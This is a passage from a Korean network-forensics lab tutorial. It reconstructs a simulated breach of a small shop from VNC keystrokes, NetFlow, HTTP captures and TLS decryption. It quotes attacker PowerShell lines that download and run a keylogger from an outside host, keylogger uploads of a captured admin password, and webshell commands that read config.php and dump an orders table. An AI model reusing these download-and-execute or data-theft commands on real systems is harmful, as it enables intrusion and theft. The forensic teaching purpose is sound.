    """Rebuild what was typed over VNC from KeyEvent messages (key-down only).
    Each line is stamped with the time of its first key.
    Input: tshark -T fields -e tcp.stream -e frame.time_epoch -e vnc.key_down -e vnc.key  (on stdin)"""
    import sys, datetime
    NAMES = {0xff0d: '[ENTER]', 0xff09: '[TAB]', 0xff08: '[BKSP]', 0xff1b: '[ESC]'}
    cur, line, start = None, '', None
    def flush():
        global line, start
        if line: print(f'  {start} UTC  {line}')
        line, start = '', None
    for row in sys.stdin:
        stream, ts, downs, keys = (row.rstrip('\n').split('\t') + ['', '', ''])[:4]
        for down, key in zip(downs.split(','), keys.split(',')):
            if down not in ('True', '1'): continue
            if stream != cur:
                flush(); print(f'tcp.stream {stream}'); cur = stream
            k = int(key, 16)
            if start is None:
                start = datetime.datetime.fromtimestamp(float(ts), datetime.timezone.utc).strftime('%Y-%m-%d %H:%M:%S')
            line += NAMES.get(k, chr(k) if 32 <= k < 127 else f'[0x{k:x}]')
            if k == 0xff0d: flush()
    flush()
    ```

**(직접 실행 결과)**

```text
$ tshark -n -r $W/vnc.pcap -Y 'vnc.key' -T fields -e tcp.stream -e frame.time_epoch -e vnc.key_down -e vnc.key | python3 $S/vnckeys512.py
tcp.stream 642
  2026-11-24 06:08:31 UTC  powershell[ENTER]
  2026-11-24 06:09:20 UTC  iwr http://203.0.113.150/u/kbm.exe -OutFile $env:APPDATA\kbm.exe[ENTER]
  2026-11-24 06:10:03 UTC  iwr http://203.0.113.150/u/kbm.dat -OutFile $env:APPDATA\kbm.dat[ENTER]
  2026-11-24 06:10:48 UTC  start $env:APPDATA\kbm.exe[ENTER]
  2026-11-24 06:11:20 UTC  exit[ENTER]
tcp.stream 643
  2026-11-25 04:07:23 UTC  203.0.113.150/u/gallery-lite.zip[ENTER]
  2026-11-25 04:09:18 UTC  shop.hangyeol.example/admin[ENTER]
  2026-11-25 04:09:41 UTC  hjyoon[TAB]Gyeol!Clay2026[ENTER]
```

??? success "답"
    - **11-24 06:08** 첫 세션: PowerShell을 열고 `203.0.113.150`에서 `kbm.exe`와 `kbm.dat`을 내려받아 `kbm.exe`를 실행했어요.
    - **11-25 04:07** 두 번째 세션: 브라우저로 `gallery-lite.zip`을 내려받고, 관리자 페이지에 **혜진 님의 아이디와 비밀번호**&#8203;로 로그인했어요.

    공격자는 관리자 비밀번호를 **어떻게 알았을까요?** 다음 단계에서 답이 나와요.

## 6. 5단계 — 원격 조작 중 PC가 한 일 { #step-downloads }

**질문 12. 첫 원격 세션 동안 관리용 PC는 VNC와 DNS 말고 어떤 통신을 했나요? 그 뒤에도 이어진 통신이 있나요?**

**(직접 실행 결과)**

```text
$ nfdump -R gw/netflow/eth1 -O tstart -o "$F" 'host 10.20.0.42 and not port 5900 and not port 53 and not host 10.20.0.10' -t 2026/11/24.06:02:00-2026/11/24.06:17:00
Date first seen             Duration     Proto      Src IP Addr:Port          Dst IP Addr:Port   Packets    Bytes
2026-11-24 06:09:36.400     00:00:00.518 TCP         10.20.0.42:50061 ->    203.0.113.150:80           6      407
2026-11-24 06:09:36.480     00:00:00.358 TCP      203.0.113.150:80    ->       10.20.0.42:50061       38    50303
2026-11-24 06:10:17.900     00:00:00.484 TCP         10.20.0.42:50063 ->    203.0.113.150:80           6      407
2026-11-24 06:10:17.980     00:00:00.324 TCP      203.0.113.150:80    ->       10.20.0.42:50063        4     1328
Summary: total flows: 4, total bytes: 52445, total packets: 54, avg bps: 9993, avg pps: 1, avg bpp: 971
Time window: 2026-11-24 06:02:00 - 2026-11-24 06:17:00
Total flows processed: 1398, passed: 4, Blocks skipped: 0, Bytes read: 106248
Sys: 0.0000s User: 0.0079s Wall: 0.0041s flows/second: 340493.4 Runtime: 0.0041s
$ nfdump -R gw/netflow/eth1 -q -O tstart -o 'fmt:%ts %dap %byt' 'src host 10.20.0.42 and dst host 198.51.100.88'
2026-11-24 06:41:05.200    198.51.100.88:80         462
2026-11-24 07:12:44.800    198.51.100.88:80         499
2026-11-24 07:43:19.500    198.51.100.88:80         563
2026-11-24 08:14:02.900    198.51.100.88:80         499
2026-11-24 09:20:37.100    198.51.100.88:80         466
2026-11-25 00:15:51.000    198.51.100.88:80         458
2026-11-25 04:42:10.600    198.51.100.88:80         619
2026-11-25 05:30:08.300    198.51.100.88:80         454
```

??? success "답"
    - 06:09:36과 06:10:17에 `203.0.113.150:80`에서 각각 약 50 KB, 1.3 KB를 받았어요. 키 입력의 `iwr` 두 줄과 시각이 맞아요. **평문 HTTP**&#8203;라 내용을 바로 볼 수 있어요.
    - 그 뒤로 `198.51.100.88:80`에 **30분 이상 간격**&#8203;으로 450~620 바이트짜리 연결이 이어져요. 크기가 작고 일정한, **주기적인 업로드**&#8203;예요.

**질문 13. pcap에서 이 HTTP 요청들을 보세요. URI와 User-Agent는?**

**(직접 실행 결과)**

```text
$ for f in gw/pcaps/eth1_*; do tcpdump -n -r $f -w $W/http.$(basename $f) "host 10.20.0.42 and tcp port 80" 2>/dev/null; done
$ mergecap -F pcap -w $W/http.pcap $W/http.eth1_*
$ tshark -n -r $W/http.pcap -Y 'http.request and (ip.dst == 203.0.113.150 or ip.dst == 198.51.100.88)' -T fields -e frame.time -e http.request.method -e http.host -e http.request.uri -e http.user_agent
Nov 24, 2026 06:09:36.561000000 UTC	GET	203.0.113.150	/u/kbm.exe	Mozilla/5.0 (Windows NT; Windows NT 10.0; ko-KR) WindowsPowerShell/5.1.26100.2161
Nov 24, 2026 06:10:18.061000000 UTC	GET	203.0.113.150	/u/kbm.dat	Mozilla/5.0 (Windows NT; Windows NT 10.0; ko-KR) WindowsPowerShell/5.1.26100.2161
Nov 24, 2026 06:41:05.341000000 UTC	POST	logs.telemetry-sync.example	/v1/up	kbm/2.1
Nov 24, 2026 07:12:44.941000000 UTC	POST	logs.telemetry-sync.example	/v1/up	kbm/2.1
Nov 24, 2026 07:43:19.641000000 UTC	POST	logs.telemetry-sync.example	/v1/up	kbm/2.1
Nov 24, 2026 08:14:03.041000000 UTC	POST	logs.telemetry-sync.example	/v1/up	kbm/2.1
Nov 24, 2026 09:20:37.241000000 UTC	POST	logs.telemetry-sync.example	/v1/up	kbm/2.1
Nov 25, 2026 00:15:51.141000000 UTC	POST	logs.telemetry-sync.example	/v1/up	kbm/2.1
Nov 25, 2026 04:07:40.361000000 UTC	GET	203.0.113.150	/u/gallery-lite.zip	Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/142.0.0.0 Safari/537.36 Edg/142.0.0.0
Nov 25, 2026 04:42:10.741000000 UTC	POST	logs.telemetry-sync.example	/v1/up	kbm/2.1
Nov 25, 2026 05:30:08.441000000 UTC	POST	logs.telemetry-sync.example	/v1/up	kbm/2.1
```

??? success "답"
    - 내려받기 두 건의 User-Agent는 **`WindowsPowerShell/5.1`**&#8203;이에요. 사람이 브라우저로 받은 게 아니라 PowerShell `iwr`(Invoke-WebRequest)로 받았다는 뜻이고, 키 입력과도 맞아요.
    - 업로드는 `logs.telemetry-sync.example`의 `/v1/up`으로 가는 `POST`, User-Agent는 **`kbm/2.1`**&#8203;이에요. 내려받은 프로그램 이름과 같아요.
    - 11-25 04:07의 `gallery-lite.zip`은 브라우저(Edge) User-Agent예요. 원격 사용자가 PC의 브라우저로 받았기 때문이에요.

**질문 14. 서버가 돌려준 파일을 꺼내 크기, 해시, 형식을 확인하세요.**

**(직접 실행 결과)**

```text
$ mkdir $W/obj; tshark -n -r $W/http.pcap --export-objects http,$W/obj >/dev/null
$ cd $W/obj; for f in kbm.exe kbm.dat gallery-lite.zip; do echo "$(md5sum $f)  $(stat -c %s $f) bytes  $(file -b $f | cut -c1-50)"; done
3175a27cda62de2307c5c1a385844582  kbm.exe  48640 bytes  PE Unknown PE signature 0x1a27 (DLL) x86-64 (strip
4702d299fe43f3556f0586caf6a35e9e  kbm.dat  1026 bytes  ASCII text
e9b5a83d1b3ecb631ab000722a175058  gallery-lite.zip  6497 bytes  Zip archive data, at least v2.0 to extract, compre
$ unzip -l $W/obj/gallery-lite.zip
Archive:  /tmp/p5/512/work/obj/gallery-lite.zip
  Length      Date    Time    Name
---------  ---------- -----   ----
     4844  2026-11-20 09:00   gallery-lite/gallery-lite.php
     1377  2026-11-20 09:00   gallery-lite/cache.php
---------                     -------
     6221                     2 files
$ head -4 $W/obj/kbm.dat
# kbm settings
url=http://logs.telemetry-sync.example/v1/up
every=1800
max=2048
```

??? success "답"
    | 파일 | 크기 | 형식 | 메모 |
    | --- | --- | --- | --- |
    | `kbm.exe` | 48,640 | PE(윈도우 실행 파일 형식) | 실습에서는 앞부분만 흉내 낸 가짜 |
    | `kbm.dat` | 1,026 | 텍스트 | **설정 파일**: 업로드 주소, 간격(`every=1800`초 = 30분), 키보드 배열 |
    | `gallery-lite.zip` | 6,497 | ZIP | `gallery-lite.php`와 **`cache.php`** |

    `kbm.dat`의 업로드 주소와 30분 간격이 질문 12의 주기적인 연결과 맞아요. 실제 사건이라면 이 파일들을 악성코드 분석가에게 넘기고, 해시를 위협 정보 공유(5.11강)에 써요. 그리고 `gallery-lite.zip` 안의 **`cache.php`**&#8203;가 바로 웹 로그의 그 파일이에요. **내려받은 파일 → 업로드한 플러그인 → 외부에서 쓴 웹셸**&#8203;이 이어졌어요.

**질문 15. 키로거가 올려 보낸 내용은?**

본문은 `id=POS-ADMIN&v=2.1&d=<Base64>` 꼴이에요. `d`를 풀어 봐요.

??? example "kbm512.py — 업로드 내용 풀기"
    ```python
    """Decode the logger's uploads. Input: tshark -T fields -e frame.time_epoch -e urlencoded-form.value (stdin)."""
    import base64, datetime, sys
    for row in sys.stdin:
        ts, vals = row.rstrip('\n').split('\t')
        host, ver, data = vals.split(',')
        t = datetime.datetime.fromtimestamp(float(ts), datetime.timezone.utc).strftime('%m-%d %H:%M:%S')
        text = base64.b64decode(data).decode()
        print(f'{t} UTC  {host} v{ver}\n' + ''.join('    ' + l + '\n' for l in text.rstrip('\n').split('\n')))
    ```

**(직접 실행 결과)**

```text
$ tshark -n -r $W/http.pcap -Y 'http.request.method == "POST"' -T fields -e frame.time_epoch -e urlencoded-form.value | python3 $S/kbm512.py
11-24 06:41:05 UTC  POS-ADMIN v2.1
    [PowerShell] exit[ENTER]
    [Explorer] 

11-24 07:12:44 UTC  POS-ADMIN v2.1
    [Outlook] Re: kiln schedule[ENTER]Thursday works, thanks[ENTER]

11-24 07:43:19 UTC  POS-ADMIN v2.1
    [Edge] New tab
    shop.hangyeol.example/admin[ENTER]
    [Edge] Log in - Hangyeol Admin
    hjyoon[TAB]Gyeol!Clay2026[ENTER]

11-24 08:14:03 UTC  POS-ADMIN v2.1
    [Excel] orders-nov.xlsx
    12[TAB]Celadon cup set[TAB]84000[ENTER]

11-24 09:20:37 UTC  POS-ADMIN v2.1
    [Edge] Naver
    gas kiln repair seoul[ENTER]

11-25 00:15:51 UTC  POS-ADMIN v2.1
    [Edge] New tab
    mail.example[ENTER]

11-25 04:42:10 UTC  POS-ADMIN v2.1
    [Edge] New tab
    203.0.113.150/u/gallery-lite.zip[ENTER]
    shop.hangyeol.example/admin[ENTER]
    [Edge] Log in - Hangyeol Admin
    hjyoon[TAB]Gyeol!Clay2026[ENTER]

11-25 05:30:08 UTC  POS-ADMIN v2.1
    [Edge] Plugins - Hangyeol Admin
```

??? success "답"
    **11-24 07:43** 업로드에 혜진 님이 07:31에 관리자 페이지에 로그인하며 친 **아이디와 비밀번호**(`hjyoon` / `Gyeol!Clay2026`)가 그대로 들어 있어요. 공격자는 이걸 받아 이튿날 같은 비밀번호로 로그인했어요(질문 11). 창 제목까지 남아서 어떤 프로그램에 무엇을 쳤는지도 보여요. 메일 답장, 엑셀 주문표, 검색어까지요. 이 PC에서 친 **모든 비밀번호를 바꿔야** 해요.

    11-25 04:42 업로드에는 원격 사용자가 VNC로 친 내용도 들어 있어요. VNC로 보낸 키 입력도 PC 입장에서는 키보드 입력이라 키로거가 같이 기록했어요.

## 7. 6단계 — TLS 복호화 { #step-tls }

웹셸에 무엇을 시켰는지는 HTTPS 안에 있어요. 443번만 잘라 합치고, 먼저 **어떤 암호 스위트**&#8203;로 연결됐는지 봐요.

**질문 16. 서버가 고른 암호 스위트를 클라이언트별로 세어 보세요. 서버 개인키로 풀 수 있는 연결은?**

**(직접 실행 결과)**

```text
$ for f in gw/pcaps/eth1_*; do tcpdump -n -r $f -w $W/https.$(basename $f) "tcp and port 443" 2>/dev/null; done
$ mergecap -F pcap -w $W/https.pcap $W/https.eth1_*
$ tshark -n -r $W/https.pcap -Y 'tls.handshake.type == 2' -T fields -e ip.dst -e tls.handshake.ciphersuite | sort | uniq -c
     10 10.20.0.42	0xc02f
      9 192.0.2.201	0x002f
      2 192.0.2.201	0xc02f
      2 198.51.100.30	0xc02f
```

??? success "답"
    | 값 | 암호 스위트 | 키 교환 | 서버 개인키로 복호화 |
    | --- | --- | --- | --- |
    | `0xc02f` | TLS_ECDHE_RSA_WITH_AES_128_GCM_SHA256 | **ECDHE**(임시 키) | **안 됨** |
    | `0x002f` | TLS_RSA_WITH_AES_128_CBC_SHA | **RSA**(서버 공개키로 비밀 전달) | **됨** |

    5.1강·5.4강에서 본 것처럼, ECDHE는 연결마다 임시 키를 만들어서(**전방 비밀성**) 서버 개인키가 있어도 지난 세션을 풀 수 없어요. 반면 RSA 키 교환은 클라이언트가 만든 비밀을 **서버 공개키로 암호화해 보내니**, 개인키가 있으면 그 비밀을 꺼낼 수 있어요.

    `192.0.2.201`의 연결 11개 가운데 9개(POST 9건)가 RSA 키 교환이에요. 이 서버가 오래된 클라이언트를 위해 **RSA 키 교환을 허용**&#8203;해 뒀고, 공격자의 도구가 그걸 골랐어요. 설정의 약점이 이번에는 조사에 도움이 됐어요. 관리용 PC의 관리자 세션과 GET 두 건은 ECDHE라 **풀 수 없어요.** 그래서 플러그인 업로드 자체는 웹 로그와 VNC 키 입력으로만 확인돼요.

**질문 17. 서버 개인키로 복호화해서 웹셸에 보낸 명령을 모두 보세요.**

tshark에서는 `-o "uat:rsa_keys:\"<키 파일>\",\"\""`로 RSA 키를 줘요(Wireshark에서는 Preferences → RSA Keys). 아래에서는 그 문자열을 `$K`에 담아 썼어요.

**(직접 실행 결과)**

```text
$ cp web/etc/tls/shop.hangyeol.example.key $W/
$ echo "$K"
uat:rsa_keys:"/tmp/p5/512/work/shop.hangyeol.example.key",""
$ tshark -n -r $W/https.pcap -o "$K" -Y 'http.request' -T fields -e frame.time -e ip.src -e tcp.srcport -e http.request.method -e urlencoded-form.value
Nov 25, 2026 13:14:02.409336000 UTC	192.0.2.201	50340	POST	sys,id
Nov 25, 2026 13:14:40.910482000 UTC	192.0.2.201	50347	POST	sys,uname -a
Nov 25, 2026 13:15:13.310390000 UTC	192.0.2.201	50354	POST	sys,pwd
Nov 25, 2026 13:16:21.810765000 UTC	192.0.2.201	50361	POST	sys,ls -la ../../..
Nov 25, 2026 13:18:05.111386000 UTC	192.0.2.201	50368	POST	read,../../../config.php
Nov 25, 2026 13:23:47.609414000 UTC	192.0.2.201	50375	POST	sql,SHOW TABLES
Nov 25, 2026 13:25:10.210338000 UTC	192.0.2.201	50382	POST	sql,SELECT COUNT(*) FROM orders
Nov 25, 2026 13:41:26.310786000 UTC	192.0.2.201	50412	POST	dump,orders
Nov 25, 2026 13:44:51.910802000 UTC	192.0.2.201	50419	POST	sys,id
```

??? success "답"
    | 시각(UTC) | 명령(`a`, `c`) | 뜻 |
    | --- | --- | --- |
    | 13:14~13:16 | `sys`: `id`, `uname -a`, `pwd`, `ls -la ../../..` | 권한(`apache`)·시스템·위치 확인, 웹 루트 둘러보기 |
    | 13:18 | `read`: `../../../config.php` | **설정 파일 읽기**(DB 접속 정보) |
    | 13:23~13:25 | `sql`: `SHOW TABLES`, `SELECT COUNT(*) FROM orders` | 테이블 목록, 주문 건수 확인 |
    | **13:41** | **`dump`: `orders`** | **주문 테이블 통째로 내려받기**(유출 세션, 포트 50412) |
    | 13:44 | `sys`: `id` | 다시 확인 |

**질문 18. 공격자는 DB 비밀번호를 어떻게 알았나요?**

복호화된 응답을 파일로 꺼내 `config.php` 내용을 찾아봐요.

**(직접 실행 결과)**

```text
$ mkdir $W/tlsobj; tshark -n -r $W/https.pcap -o "$K" --export-objects http,$W/tlsobj >/dev/null
$ ls $W/tlsobj | wc -l
18
$ grep -l 'db_pass' $W/tlsobj/*
/tmp/p5/512/work/tlsobj/cache(9).php
$ grep -h -A4 'shop config' $W/tlsobj/*
// shop config
$db_host = 'localhost';
$db_user = 'shopapp';
$db_pass = 'Kiln-7731-glaze';
$db_name = 'hangyeol_shop';
```

??? success "답"
    13:18의 `read` 명령 응답에 `config.php`가 그대로 있어요. 웹 프로그램은 DB에 접속하려고 **설정 파일에 계정과 비밀번호를 평문으로** 두는 경우가 많아요. 웹셸은 웹 서버 권한으로 돌아가니 이 파일을 읽을 수 있고, 그 계정으로 DB를 마음대로 조회할 수 있어요. DB 비밀번호도 바꿔야 해요.

**질문 19. 유출된 자료를 되살려 보세요. 파일 이름, 크기, 내용, 건수는?**

**(직접 실행 결과)**

```text
$ tshark -n -r $W/https.pcap -o "$K" -Y 'http.response and tcp.dstport == 50412' -O http | grep -E '^    (Server|Date|Content|HTTP)|entity body'
    HTTP/1.1 200 OK\r\n
    Server: Apache\r\n
    Date: Wed, 25 Nov 2026 13:41:26 GMT\r\n
    Content-Type: application/octet-stream\r\n
    Content-Length: 477140\r\n
    Content-Disposition: attachment; filename="orders.sql"\r\n
    Content-Encoding: gzip\r\n
    Content-encoded entity body (gzip): 477140 bytes -> 2912802 bytes
$ cd $W/tlsobj; ls -S | head -1; f=$(ls -S | head -1); stat -c "%s bytes" "$f"; sha256sum "$f" | cut -c1-64; head -c 330 "$f"; echo; grep -c "^(" "$f"; grep -o "[0-9]\{15,16\}" "$f" | sort | uniq -c | sort -nr
cache(15).php
2912802 bytes
aadbb09bd49c9c316ecdf362e05faaee405d9dc6c2cdfdec7aea727872ce135e
-- lab dump: fake customers, published test card numbers
CREATE TABLE `orders` (`id` int, `name` varchar(64), `email` varchar(96), `card_no` varchar(19), `card_exp` varchar(5), `amount_krw` int, `ordered` date);
INSERT INTO `orders` VALUES
(1,'Minjun Wilson','minjun.wilson450@mail.example','5555555555554444','06/30',203000,'2025
30000
   3820 2223003122003222
   3801 378282246310005
   3786 5555555555554444
   3748 4000056655665556
   3730 4111111111111111
   3724 5105105105105100
   3704 4012888888881881
   3687 6011111111111117
```

??? success "답"
    - 응답 헤더: `Content-Disposition`의 파일 이름은 **`orders.sql`**, `Content-Encoding: gzip`, 압축된 크기 **477,140 바이트**(웹 로그의 응답 크기와 같아요) → 풀면 **2,912,802 바이트**.
    - tshark·Wireshark의 HTTP 객체 내보내기는 gzip을 **풀어서** 저장해요(`http.decompress_body` 기본값). 그래서 내보낸 파일 크기가 로그와 달라요. 압축된 원래 바이트가 필요하면 그 설정을 끄거나 TLS 스트림에서 직접 잘라 내요.
    - 내용은 `orders` 테이블의 SQL 덤프로, **30,000건**&#8203;의 이름, 메일, **카드 번호와 유효 기간**, 금액, 주문일이에요. 이 실습의 카드 번호는 공개 테스트 번호 8개를 돌려 쓴 거예요(출력 마지막).
    - 내보낸 파일의 SHA-256(`aadbb09b…`)은 실습 서버가 보낸 덤프의 해시와 같아요. 복호화와 재조립이 **한 바이트도 틀리지 않았다**&#8203;는 확인이에요. 실제 사건이라면 이 해시를 보고서에 적어 두고, 원본 덤프를 증거로 보관해요.

    가장 큰 문제는 가게가 **카드 번호를 평문으로 저장**&#8203;했다는 거예요. 예전 가게들을 닫으면서도 주문 자료를 지우지 않았고요. 결제 카드 업계 표준(PCI DSS)은 카드 번호를 저장한다면 읽을 수 없게 만들도록 요구해요. 카드사 조사 결과에 따라 벌금, 수수료 인상, 카드 결제 중단까지 이어질 수 있고, 피해 고객에게 알리고 모니터링 서비스를 제공해야 할 수도 있어요. 나라별 개인정보 유출 신고·통지 의무도 확인해야 해요.

**질문 20. NetFlow의 시작 시각(13:41:26.306)과 로그·요청 시각은 어떻게 맞춰지나요?**

**(직접 실행 결과)**

```text
$ tshark -n -r $W/https.pcap -Y 'tcp.port == 50412 and (tcp.flags == 0x002 or tcp.flags.fin == 1)' -T fields -e frame.time -e ip.src -e tcp.flags.str
Nov 25, 2026 13:41:26.306144000 UTC	192.0.2.201	··········S·
Nov 25, 2026 13:41:29.206762000 UTC	192.0.2.201	·······A···F
Nov 25, 2026 13:41:29.207036000 UTC	10.20.0.10	·······A···F
$ tshark -n -r $W/https.pcap -o "$K" -Y 'http.request and tcp.srcport == 50412' -T fields -e frame.time -e http.request.uri
Nov 25, 2026 13:41:26.310786000 UTC	/content/plugins/gallery-lite/cache.php
```

??? success "답"
    NetFlow의 시작 시각은 **첫 SYN**(13:41:26.306)이에요. 복호화한 HTTP 요청은 TLS 핸드셰이크 뒤라 4 ms쯤 늦고(13:41:26.310), 연결은 2.9초 뒤 FIN으로 끝나요. 웹 로그는 초 단위(13:41:26)라 같은 초로 보여요. 증거마다 **무엇을 언제로 기록하는지**(연결 시작, 요청 도착, 응답 완료)가 달라서 몇 초씩 어긋나는 일이 흔해요. 어긋남의 이유를 설명할 수 있으면 같은 사건으로 묶어도 돼요.

## 8. 무엇이 어떻게 이어졌나 { #story }

| 단계 | 공격자 | 우리가 본 증거 |
| --- | --- | --- |
| 정찰 | 인터넷을 훑다 열린 5900번 발견 | 바깥 NetFlow(196개 포트 SYN), 안쪽 NetFlow(넘겨 준 3개만) |
| 초기 침투 | VNC 비밀번호 무차별 대입(641번째 성공) | NetFlow(짧은 연결 수백 개), pcap(VNC 인증 결과) |
| 실행·지속 | 다른 주소에서 원격 조작, PowerShell로 키로거 설치 | NetFlow(긴 연결), pcap(키 입력, HTTP 내려받기와 파일) |
| 자격 증명 탈취 | 키로거로 관리자 비밀번호 수집 | pcap(평문 HTTP 업로드, Base64) |
| 웹셸 설치 | 관리용 PC 브라우저로 플러그인 업로드(내부 주소 제한 우회) | 웹 로그(관리자 요청), VNC 키 입력. **HTTPS 내용은 ECDHE라 못 봄** |
| 탐색·수집 | 웹셸로 시스템 확인, `config.php`에서 DB 비밀번호 | TLS 복호화(RSA 키 교환 세션) |
| 유출 | 주문 테이블 덤프(gzip 0.5 MB) | NetFlow(카드사가 알려 준 흐름), 웹 로그(크기), 복호화(내용과 해시) |

"관리자 페이지는 내부 주소에서만"이라는 통제는 **내부 PC를 장악당하자** 아무 의미가 없어졌어요. 여러 겹의 방어 가운데 하나(잊힌 포트 포워딩과 약한 VNC 비밀번호)가 뚫리자 나머지가 줄줄이 무너졌어요.

## 9. 완성한 타임라인 { #timeline }

| 시각(UTC) | 사건 | 출처 |
| --- | --- | --- |
| 11-24 00:41 | `198.51.100.30`이 가게 첫 화면 두 번 조회(혜진 님이 주소를 알려 준 지인) | 웹 로그 |
| 11-24 02:10:04 | `198.51.100.66` 포트 스캔 시작(196개 포트) | NetFlow(eth0) |
| 11-24 02:21:37 | 포트 스캔 끝. 80·443·5900만 응답 | NetFlow(eth0) |
| 11-24 02:35:12 | `198.51.100.66` VNC 무차별 대입 시작 | NetFlow, pcap |
| 11-24 05:15:12 | VNC 인증 성공(640번 실패 뒤) | pcap |
| 11-24 06:02:10 | `192.0.2.77` VNC 접속, 데스크톱 `POS-ADMIN` | NetFlow, pcap |
| 11-24 06:08:31 | 원격 사용자가 PowerShell 실행 | pcap(VNC 키 입력) |
| 11-24 06:09:36 | `kbm.exe` 내려받기(`203.0.113.150`, PowerShell) | NetFlow, pcap |
| 11-24 06:10:17 | `kbm.dat` 내려받기 | NetFlow, pcap |
| 11-24 06:10:48 | `kbm.exe` 실행(키 입력) | pcap(VNC 키 입력) |
| 11-24 06:16:32 | `192.0.2.77` VNC 연결 끝 | NetFlow |
| 11-24 06:41:05 | 키로거 첫 업로드(`198.51.100.88`, 이후 30분 이상 간격으로 8번) | NetFlow, pcap |
| 11-24 07:31:12 | 혜진 님 관리자 로그인 | 웹 로그 |
| 11-24 07:43:19 | 키로거가 관리자 아이디·비밀번호 업로드 | pcap |
| 11-25 04:05:02 | `192.0.2.77` 두 번째 VNC 접속 | NetFlow, pcap |
| 11-25 04:07:40 | `gallery-lite.zip` 내려받기(PC 브라우저) | pcap |
| 11-25 04:09:58 | 훔친 비밀번호로 관리자 로그인 | 웹 로그, pcap(VNC 키 입력) |
| 11-25 04:11:52 | 플러그인 업로드·활성화 | 웹 로그 |
| 11-25 04:12:30 | 관리용 PC에서 `cache.php` 확인 | 웹 로그 |
| 11-25 04:14:22 | 두 번째 VNC 연결 끝 | NetFlow |
| 11-25 13:12:04 | `192.0.2.201`이 `cache.php` 처음 조회 | 웹 로그 |
| 11-25 13:14:02 | 웹셸 명령 시작(`id` 등) | 웹 로그, TLS 복호화 |
| 11-25 13:18:05 | `config.php` 읽기 → DB 비밀번호 | TLS 복호화 |
| 11-25 13:41:26 | **주문 테이블 덤프 유출 시작**(0.5 MB, 2.9초) | NetFlow, 웹 로그, TLS 복호화 |
| 11-25 13:44:51 | 마지막 웹셸 명령 | 웹 로그, TLS 복호화 |

## 10. 증거별 강점과 약점 { #evidence-strengths }

| 증거 | 잘 보이는 것 | 안 보이는 것 | 이번 사건에서 |
| --- | --- | --- | --- |
| NetFlow | 누가, 언제, 얼마나. 긴 기간을 빠르게. 스캔·대입·유출의 **모양** | 내용 | 유출 흐름, 스캔, 대입, 원격 조작, 주기적 업로드 |
| 웹 서버 로그 | URL, 응답 코드와 크기, 내부/외부 주소 | POST 본문, (이번 설정에서는) User-Agent | 웹셸 경로, 플러그인 업로드, 관리자 로그인 |
| 전체 패킷 | 모든 내용(평문이면) | 암호화된 내용, 저장 공간과 처리 시간 | VNC 인증·키 입력, 내려받은 파일, 키로그 |
| TLS 복호화 | 암호화된 내용 | **ECDHE·TLS 1.3 세션은 서버 개인키로 불가**(키 로그나 TLS 검사가 필요, 5.4강·5.7강) | 웹셸 명령, 설정 파일, 유출 자료 |

- 높은 수준의 증거(NetFlow)로 **넓게 보고**, 무엇을 볼지 정한 뒤 낮은 수준의 증거(pcap)로 **좁게 깊이** 들어가요. 처음부터 pcap을 열었다면 대부분 암호화된 바이트와 화면 데이터 사이에서 헤맸을 거예요.
- 이 실습은 명령줄로 했지만, NetFlow와 로그는 SOF-ELK 같은 검색 플랫폼(2.13강), pcap은 Arkime(4.10강)에서도 같은 흐름으로 할 수 있어요. 두 방식으로 다 해 보고 어느 쪽이 빠른지 비교해 보세요.

## 11. 2026년 기준 보충 { #updates-2026 }

- **[보충] 서버 개인키로 풀 수 있는 경우는 줄고 있어요.** TLS 1.3은 RSA 키 교환을 아예 없앴고, 요즘 서버 설정은 대부분 ECDHE만 허용해요. 이번 사건에서 복호화가 된 건 서버가 **오래된 암호 스위트를 남겨 둔 덕분**&#8203;이에요. 내 조직의 서버에 대해 미리 준비하려면 TLS 검사 장비(5.7강)나 키 로그(5.4강)를 생각해 둬요.
- **[보충] nfdump 1.7.3 필터의 시간 조건**: 필터 안에 시작 시각 조건을 쓰는 대신 `-t 2026/11/24.06:02:00-2026/11/24.06:17:00`처럼 **시간 창 옵션**&#8203;을 써요. 이 옵션은 창 안에 **완전히 들어간** 흐름만 남겨요(3.3강).
- **[보충] tshark의 VNC 인증 결과**: `vnc.auth_result`는 불리언 필드라 True(1)가 실패예요. 필터는 `vnc.auth_result == 0`(성공)처럼 숫자로도 쓸 수 있어요.
- **[보충] HTTP 객체 내보내기와 압축**: Wireshark·tshark는 `Content-Encoding: gzip` 본문을 기본으로 풀어서 내보내요. 해시를 비교할 때 **압축된 바이트인지 푼 바이트인지** 꼭 적어 두세요.

## 12. 정리 { #summary }

- 한 증거만으로는 사건을 다 볼 수 없어요. **NetFlow로 넓게 → 로그로 요청 확인 → pcap으로 깊게 → 복호화로 암호 안쪽**&#8203;의 순서로 오가요.
- 바깥·안쪽 인터페이스 NetFlow는 같은 연결을 두 번 남겨요. 주소를 잇는 데 쓰고, 합계에서는 두 번 세지 않아요.
- 스캔(많은 포트, 짧은 SYN), 무차별 대입(같은 상대, 수백 번의 짧은 연결, 실패 뒤 성공 한 번), 유출(큰 바깥 방향 바이트)은 NetFlow에서도 **모양**&#8203;이 뚜렷해요.
- 평문 프로토콜(VNC, HTTP)은 키 입력, 내려받은 파일, 업로드 내용까지 보여 줘요.
- 서버 개인키로는 **RSA 키 교환 세션만** 풀려요. 어떤 세션이 왜 안 풀리는지 설명할 수 있어야 해요.
- 타임라인은 찾는 순서대로 쌓고 계속 다시 정렬해요. 증거마다 기록하는 "시각"의 의미가 다르다는 것도 함께 적어요.

## 복습 문제 { #review }

**문제 1. (중복 흐름)** 유출 흐름의 "총 바이트"를 보고서에 쓰려고 `nfdump -R gw/netflow`의 합계 1,010,910 바이트를 그대로 적었어요. 무엇이 문제일까요?

??? success "정답과 해설"
    바깥(eth0)과 안쪽(eth1) 인터페이스가 **같은 연결을 한 번씩** 기록해서 두 배가 됐어요. 한쪽 인터페이스만(예: `-R gw/netflow/eth0`) 골라 합하면 505,455 바이트예요. 어느 쪽을 썼는지 보고서에 적어요.

**문제 2. (복호화 실패)** 관리용 PC에서 한 관리자 로그인과 플러그인 업로드 세션은 서버 개인키를 넣어도 풀리지 않았어요. 왜이고, 그럼 업로드는 어떻게 입증할까요?

??? success "정답과 해설"
